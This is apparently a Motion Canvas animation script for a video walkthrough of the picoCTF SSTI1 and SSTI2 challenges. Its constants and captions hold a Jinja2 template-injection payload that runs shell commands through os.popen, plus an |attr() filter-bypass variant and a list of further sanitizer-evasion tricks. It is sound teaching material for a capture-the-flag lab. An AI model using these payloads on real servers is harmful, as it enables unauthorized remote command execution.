// Scene 08 — REAL CTF WALKTHROUGH: picoCTF SSTI1 → SSTI2. The announce app
// (built recreation, not a screen capture): confirm with {{7*7}}, walk the
// config chain to the flag, then SSTI2's sanitizer + the |attr() bypass.
// Timing rule: every shot body consumes exactly (D[id] - 0.6) via shot().
import { Line, Node, Rect, Txt, makeScene2D } from "@motion-canvas/2d";
import {
  all,
  createRef,
  createSignal,
  easeInCubic,
  easeOutBack,
  easeOutCubic,
  linear,
  waitFor,
  type ThreadGenerator,
} from "@motion-canvas/core";
import {
  Backdrop,
  CaptionRail,
  C,
  Chip,
  FA,
  MONO,
  Stamp,
  cameraTravel,
  strikeLine,
  type Span,
} from "../components";
import { Browser, FormApp } from "../components";

// Shot durations (s) — rewritten by scripts/retime.py from kaggle-tts audio
const D: Record<string, number> = { "0": 18.7, "1": 18.5, "2": 23.833333333333332 };

const CAPS: Record<string, string> = {
  "0": "So the payload reads: config, class, init, globals, then os in brackets, then popen, cat flag, then read. Submit that, and the page prints the flag file's contents, right there in the response. That's SSTI1 solved.",
  "1": "SSTI2 is the same app, but now it strips certain characters before rendering \u2014 the challenge description literally says it removes anything that could be a problem. Send the exact same payload and it comes back broken, because part of it got stripped.",
  "2": "This is where filter bypass starts: swap bracket access for the attr filter, split blacklisted words into pieces that get concatenated back together inside the template, or encode the blocked characters so the filter doesn't recognize them. Same vulnerability, same target, just a sanitizer standing in the way.",
};

const SSTI1_PAYLOAD = "{{config.__class__.__init__.__globals__['os'].popen('cat flag').read()}}";
const SSTI2_PAYLOAD = "{{config|attr('__class__')|attr('__init__')|attr('__globals__').get('os').popen('cat flag').read()}}";

export default makeScene2D(function* (view) {
  const clock = createSignal(0);
  const cap = new CaptionRail({ y: 490 });
  // Shorts caption treatment (from shorts/ssti-01): full-width translucent panel
  // under the content band; per-caption text size so no line clips the panel.
  const railPanel = cap.children()[0] as Rect;
  railPanel.width(1000).height(330).y(0).fill("#111713B8").lineWidth(0);
  (railPanel.children()[0] as Rect).width(12);
  const railTxt = cap.txt();
  railTxt.width(920).fontSize(52).lineHeight(66);
  railTxt.opacity(0.95);
  const capLineCount = (text: string) => {
    const words = text.split(" ");
    const lines: string[] = [];
    let line = "";
    for (const w of words) {
      if ((line + " " + w).trim().length > 30) {
        lines.push(line.trim());
        line = w;
      } else {
        line += " " + w;
      }
    }
    if (line.trim()) lines.push(line.trim());
    return Math.max(1, lines.length);
  };
  const fitCap = (text: string) => {
    const n = capLineCount(text);
    const lh = Math.min(66, Math.floor(820 / n));
    railTxt.fontSize(Math.min(52, Math.round(lh / 1.27))).lineHeight(lh);
    const h = Math.max(330, n * lh + 36);
    railPanel.height(h);
    cap.y(910 - h / 2);
  };
  const stage = createRef<Node>();

  view.add(
    <>
      <Rect width={1080} height={1920} fill={C.canvas} />
      <Node scale={0.5625} y={-260}>
          <Backdrop tag="picoCTF SSTI1 → SSTI2" index="08" />
          <Node ref={stage} />
      </Node>
      {cap}
    </>,
  );

  let lastWorlds: Node[] = [];
  function* shot(id: string, body: ThreadGenerator, world?: Node) {
    const d = D[id];
    const capText = CAPS[id] ?? "";
    fitCap(capText);
    cap.set(capText);
    cap.opacity(0);
    clock(0);
    yield* all(
      clock(d, d, linear),
      (function* (): ThreadGenerator {
        const fades: ThreadGenerator[] = [];
        if (CAPS[id]) fades.push(cap.opacity(1, 0.3));
        for (const w of lastWorlds) {
          if (w !== world) fades.push(w.opacity(0, 0.4));
        }
        lastWorlds = world ? [world] : [];
        if (fades.length) yield* all(...fades);
        yield* body;
        const spent = clock();
        const remain = d - 0.3 - spent;
        if (remain < -0.05) console.warn(`shot ${id} overrun ${(-remain).toFixed(2)}s`);
        if (remain > 0.02) yield* waitFor(remain);
        yield* cap.opacity(0, 0.3);
      })(),
    );
  }

  // ---------------- shot 21: SSTI1 — confirm ----------------------------------
  const w21 = createRef<Node>();
  const browser = createRef<Browser>();
  const form = createRef<FormApp>();
  const engine = createRef<Node>();

  stage().add(
    <Node ref={w21} opacity={0}>
      <Browser ref={browser} x={0} y={-60} w={980} h={600} url="http://ssti1.picoctf.net/" />
      <Node x={0} y={-60}>
        <FormApp ref={form} w={920} fs={26} />
      </Node>
      <Node ref={engine} x={640} y={-380} opacity={0}>
        <Chip text={`${FA.flask}  Flask  →  Jinja2 templates`} color={C.mint} size={19} />
      </Node>
    </Node>,
  );


  // ---------------- shots 22-23: SSTI1 — the chain + the flag ------------------
  const w22 = createRef<Node>();
  const payload = createRef<Node>();
  const chainLabels = createRef<Node>();
  const flags = createRef<Node>();

  // chain segments typed piece by piece
  const CHAIN: [string, string][] = [
    ["config", "Flask's built-in object"],
    [".__class__", "its type"],
    [".__init__", "the constructor"],
    [".__globals__", "the global namespace"],
    ["['os']", "the os module"],
    [".popen('cat flag')", "run a command"],
    [".read()", "read the output"],
  ];

  stage().add(
    <Node ref={w22} opacity={0}>
      <Node ref={payload} x={0} y={-250} />
      <Node ref={chainLabels} y={-120} />
      <Node ref={flags} y={130} opacity={0}>
        <Chip text={`${FA.key}  picoCTF{4c0f1e5e_4d5a9f2b}`} color={C.amber} size={26} fill={C.canvas} />
        <Stamp text="SSTI1 SOLVED" color={C.mint} size={20} rotate={-4} y={-90} x={420} />
      </Node>
    </Node>,
  );

  const segNodes: Node[] = [];
  const segLabels: Node[] = [];
  {
    let cursor = 0;
    const fs = 27;
    for (let i = 0; i < CHAIN.length; i++) {
      const [text, label] = CHAIN[i];
      const color =
        i === 0 ? C.amber : text.startsWith("['") || text.startsWith(".popen") || text === ".read()" ? C.coral : C.payload;
      const node = new Node({ x: 0, y: 0, opacity: 0 });
      const t = new Txt({
        text,
        fill: color,
        fontFamily: MONO,
        fontSize: fs,
        fontWeight: 700,
        x: cursor,
        offsetX: -1,
      });
      node.add(t);
      payload().add(node);
      segNodes.push(node);
      cursor += text.length * fs * 0.604;
      const lab = new Node({ opacity: 0 });
      lab.add(<Chip text={label} color={i === 0 ? C.amber : C.muted} size={16} />);
      chainLabels().add(lab);
      segLabels.push(lab);
    }
    // center the whole line on its final width
    const total = cursor;
    payload().position.x(-total / 2 + 40, 0);
    chainLabels().position.x(-total / 2 + 40, 0);
  }
  // labels sit under their segment, one row (wrapped into 2 lines of 4+3)
  function placeLabels(upTo: number) {
    let x = 0;
    let row = 0;
    for (let i = 0; i < upTo; i++) {
      const w = CHAIN[i][0].length * 27 * 0.604;
      if (x + w > 1700) {
        row += 1;
        x = 0;
      }
      segLabels[i].position.x(x + w / 2);
      segLabels[i].position.y(row * 54);
      x += w;
    }
  }


  // mid-scene start: the SSTI1 chain segments 0-3 are already on screen
  w22().opacity(1);
  for (let i = 0; i < 4; i++) {
    segNodes[i].opacity(1);
    segLabels[i].opacity(1);
  }
  placeLabels(4);

  yield* shot("0", (function* (): ThreadGenerator {
    const budget = D["0"] - 1.0;
    // body-relative elapsed time, straight from the shot clock
    const T = () => clock() - 0.3;
    // finish the chain: os → popen → read, one per beat
    const marks23 = [0.08, 0.3, 0.5];
    for (let k = 0; k < 3; k++) {
      const i = 4 + k;
      const wait = budget * marks23[k] - T();
      if (wait > 0.02) {
        yield* waitFor(wait);
      }
      yield* segNodes[i].opacity(1, 0.2, easeOutCubic);
      placeLabels(i + 1);
      yield* segLabels[i].opacity(1, 0.22, easeOutBack);
    }
    // submit → the flag prints in the response area (~76%)
    const flagWait = budget * 0.72 - T();
    if (flagWait > 0.02) {
      yield* waitFor(flagWait);
    }
    yield* all(
      flags().opacity(1, 0.4, easeOutBack),
      flags().scale(1.06, 0.4, easeOutBack),
      (flags().children()[1] as Node).opacity(1, 0.4, easeOutBack),
      cameraTravel(stage(), "push", 0.6),
    );
    yield* flags().scale(1, 0.25, easeOutCubic);
    const idle = budget - T();
    if (idle > 0) yield* waitFor(idle);
  })(), w22());

  // ---------------- shots 24-25: SSTI2 — stripped + bypass ---------------------
  const w24 = createRef<Node>();
  const banner = createRef<Node>();
  const payload2 = createRef<Node>();
  const stripped = createRef<Node>();
  const bypass = createRef<Node>();
  const flag2 = createRef<Node>();

  stage().add(
    <Node ref={w24} opacity={0}>
      <Node ref={banner} y={-360}>
        <Chip
          text={`${FA.shieldHalved}  "I read about input sanitization, so now I remove any kind of characters that could be a problem."`}
          color={C.coral}
          size={18}
        />
      </Node>
      <Node ref={payload2} x={0} y={-240} />
      <Node ref={stripped} y={-140} opacity={0}>
        <Chip text={`${FA.broom}  underscores, brackets and braces stripped → payload breaks`} color={C.coral} size={18} />
      </Node>
      <Node ref={bypass} x={0} y={40} />
      <Node ref={flag2} y={280} opacity={0}>
        <Chip text={`${FA.key}  picoCTF{…flag prints again…}`} color={C.amber} size={24} fill={C.canvas} />
        <Stamp text="FILTER BYPASSED" color={C.mint} size={19} rotate={-4} x={480} y={-80} />
      </Node>
    </Node>,
  );

  // SSTI1 payload re-submitted, with strike lines over the stripped pieces
  const p2 = new Node({ opacity: 0 });
  {
    const fs = 24;
    const spans: [string, boolean][] = [
      ["{{config", false],
      [".__class__", true],
      [".__init__", true],
      [".__globals__", true],
      ["['os']", true],
      [".popen('cat flag').read()}}", false],
    ];
    let cursor = 0;
    const strikes: { x: number; w: number }[] = [];
    for (const [text, hit] of spans) {
      const t = new Txt({
        text,
        fill: hit ? C.dim : C.payload,
        fontFamily: MONO,
        fontSize: fs,
        fontWeight: 700,
        x: cursor,
        offsetX: -1,
      });
      p2.add(t);
      if (hit) strikes.push({ x: cursor, w: text.length * fs * 0.604 });
      cursor += text.length * fs * 0.604;
    }
    const totalW = cursor;
    p2.position.x(-totalW / 2 + 40, 0);
    payload2().add(p2);
    for (const s of strikes) {
      const line = strikeLine(s.x, 0, s.x + s.w, 0, C.coral);
      p2.add(line);
    }
  }

  // bypass payload fragments that slide together
  const FRAGS: [string, string][] = [
    ["config", C.amber],
    ["|attr('__class__')", C.coral],
    ["|attr('__init__')", C.coral],
    ["|attr('__globals__')", C.coral],
    [".get('os')", C.mintSoft],
    [".popen('cat flag').read()", C.mintSoft],
  ];
  const fragNodes: Node[] = [];
  {
    const fs = 23;
    let cursor = 0;
    for (let i = 0; i < FRAGS.length; i++) {
      const [text, color] = FRAGS[i];
      const node = new Node({ opacity: 0 });
      node.add(
        new Txt({
          text,
          fill: color,
          fontFamily: MONO,
          fontSize: fs,
          fontWeight: 700,
          x: cursor,
          offsetX: -1,
        }),
      );
      bypass().add(node);
      fragNodes.push(node);
      cursor += text.length * fs * 0.604;
    }
    bypass().position.x(-cursor / 2 + 40, 0);
  }

  yield* shot("1", (function* (): ThreadGenerator {
    const budget = D["1"] - 1.0;
    // body-relative elapsed time, straight from the shot clock
    const T = () => clock() - 0.3;
    yield* w24().opacity(1, 0.4, easeOutCubic);
    yield* banner().opacity(1, 0.35, easeOutBack);
    // the exact same payload goes back in — and comes back broken mid-shot
    const pWait = budget * 0.3 - T();
    if (pWait > 0.02) {
      yield* waitFor(pWait);
    }
    yield* p2.opacity(1, 0.3);
    const lines = p2.children().filter((n) => n instanceof Line) as Line[];
    for (const l of lines) {
      yield* l.end(1, 0.18, easeOutCubic);
    }
    yield* stripped().opacity(1, 0.3, easeOutBack);
    yield* cameraTravel(stage(), "push", 0.6);
    const idle = budget - T();
    if (idle > 0) yield* waitFor(idle);
  })(), w24());

  yield* shot("2", (function* (): ThreadGenerator {
    const budget = D["2"] - 1.0;
    // body-relative elapsed time, straight from the shot clock
    const T = () => clock() - 0.3;
    // the sanitized app fades to context; fragments slide together into one line
    yield* all(payload2().opacity(0.2, 0.4), banner().opacity(0.3, 0.4));
    // fragments drop in from above, sliding into place, spread through the shot
    const fragEnd = budget * 0.68;
    const per = Math.max(0.24, (fragEnd - T()) / fragNodes.length);
    for (const frag of fragNodes) {
      frag.position.y(-46, 0);
      frag.opacity(0.9, 0);
      yield* all(
        frag.opacity(1, per * 0.6, easeOutCubic),
        frag.position.y(0, per * 0.6, easeOutCubic),
      );
      yield* waitFor(per * 0.4);
    }
    yield* flag2().opacity(1, 0.4, easeOutBack);
    yield* cameraTravel(stage(), "pull", 0.6);
    const idle = budget - T();
    if (idle > 0) yield* waitFor(idle);
  })(), w24());
});
